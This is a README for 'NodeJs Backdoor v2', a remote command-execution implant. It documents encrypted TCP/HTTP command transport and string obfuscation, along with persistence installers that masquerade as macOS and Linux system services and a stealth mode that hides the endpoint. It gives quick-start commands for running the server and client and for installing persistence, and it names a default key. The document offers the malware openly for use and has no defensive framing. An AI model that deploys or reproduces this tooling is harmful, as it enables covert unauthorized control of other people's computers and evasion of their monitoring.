# NodeJs Backdoor v2

Enhanced version of the original Node.js backdoor. Single port, AES-256-GCM encrypted.

## Changes from v1

| v1 | v2 |
|----|----|
| Web + Telnet conflict on port 3000 | Single port, HTTP+TCP auto-detect |
| Plaintext commands in URL/stream | AES-256-GCM encryption |
| `child_process.exec` direct | PBKDF2 key derivation + encrypted transport |
| No persistence | launchd (macOS) / systemd (Linux) installers |
| Old callback style | Modern JS with Promises |
| Hardcoded strings | String obfuscation (concat-based) |

## Files

```
v2/
├── server.js          # Core: encrypted backdoor server
├── client.js          # CLI client to send encrypted commands
├── package.json
├── install_macos.sh   # Persistence via launchd (masquerades as softwareupdated)
├── install_linux.sh   # Persistence via systemd (masquerades as systemd-resolved)
└── README.md
```

## Quick Start

### Server

```bash
# Default key + port 3000
node server.js

# Custom port + key
NODE_BK_PORT=8080 NODE_BK_KEY=mysecret node server.js
```

### Client

```bash
# TCP mode (default)
node client.js <host> <port> "whoami"

# HTTP mode (POST, looks like normal traffic)
node client.js --http <host> <port> "ls -la"

# Pipe mode
echo "whoami" | node client.js --tcp 192.168.1.1 3000
```

Key must match server (env `NODE_BK_KEY` or default `BK_DEFAULT_KEY_v2_2024`).

### Persistence

```bash
# macOS
bash install_macos.sh [port] [key]

# Linux
sudo bash install_linux.sh [port] [key]
```

## Protocol

### TCP
1. Client encrypts `cmd` → `base64(iv(12) + tag(16) + ciphertext)` + `\n`
2. Server decrypts, executes, encrypts output, sends back + `\n`

### HTTP
1. Client POSTs encrypted command as raw body to `/`
2. Server returns encrypted output as response body
3. Non-POST requests return `{}` (stealth)

## Encryption

- AES-256-GCM with random IV per message
- Key derived via PBKDF2-SHA512 (100k iterations) from secret + salt
- No plaintext commands or responses on wire

## Requirements

- Node.js >= 14 (uses only built-in modules: `crypto`, `net`, `http`, `child_process`)
